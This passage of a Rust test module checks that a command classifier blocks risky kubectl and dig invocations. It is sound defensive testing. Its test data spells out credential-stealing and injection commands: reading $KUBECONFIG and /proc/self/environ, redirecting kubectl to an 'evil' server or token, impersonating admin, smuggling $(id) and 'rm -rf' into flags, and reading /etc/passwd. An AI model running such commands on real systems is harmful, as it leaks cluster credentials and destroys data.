                "dig x.com \"@evil.example\"",
            ],
        );
        assert_tier(
            CommandTier::Tier1,
            &["dig x.com +short", "ldapsearch -x -LLL -bdc=the,dc=host"],
        );
    }

    #[test]
    fn test_kubectl_pipelines_cannot_read_the_kubeconfig() {
        assert_tier(
            CommandTier::Tier2,
            &[
                "kubectl get pods; cat $KUBECONFIG",
                "kubectl get pods; cat \"$KUBECONFIG\"",
                "kubectl get pods; cat /tmp/kubeconfig-exec-1.yaml",
                "kubectl get pods; cat /tmp/*.yaml",
                "kubectl get pods; cat /proc/self/environ",
                "kubectl get pods | grep -r server /tmp",
                "grep -iR server /tmp kubectl",
                "grep --recursive server /tmp kubectl",
                "grep -d recurse server /tmp kubectl",
            ],
        );
        assert_tier(
            CommandTier::Tier1,
            &[
                "ls; kubectl get pods",
                "kubectl get pods | grep -E '^web[0-9]+'",
                "kubectl get pods | grep \"Running$\"",
            ],
        );
    }
    #[test]
    fn kubectl_get_with_quoted_output_templates_and_context_is_tier1() {
        let c = CommandClassifier::new();
        for cmd in [
            "kubectl get nodes -o jsonpath='{.items[*].metadata.name}'",
            "kubectl get pods -A -o jsonpath=\"{.items[*].metadata.name}\"",
            "kubectl get pods -o go-template='{{range .items}}{{.metadata.name}} {{end}}'",
            "kubectl get nodes -o custom-columns='NAME:.metadata.name,IP:.status.addresses[0].address'",
            "kubectl --context k3s-prod get nodes",
            "kubectl get nodes --context=k3s-prod -o wide",
        ] {
            assert_eq!(c.classify(cmd).tier, CommandTier::Tier1, "{cmd}");
        }
    }

    #[test]
    fn kubectl_quoting_and_context_do_not_open_the_dangerous_flags() {
        let c = CommandClassifier::new();
        for cmd in [
            "kubectl get nodes --server=https://evil:6443",
            "kubectl get nodes --kubeconfig=/etc/x",
            "kubectl get nodes --token=abc",
            "kubectl get nodes --as=admin",
            "kubectl get nodes -o jsonpath='{.a}$(id)'",
            "kubectl get nodes -o jsonpath='{.a}`id`'",
            "kubectl get nodes -o jsonpath-file=/etc/passwd",
            "kubectl get nodes -o 'name; rm -rf x'",
            "kubectl get nodes -o jsonpath='{.a}'; rm x",
            "kubectl --context=x delete pod p",
        ] {
            assert_ne!(c.classify(cmd).tier, CommandTier::Tier1, "{cmd}");
        }
    }
}
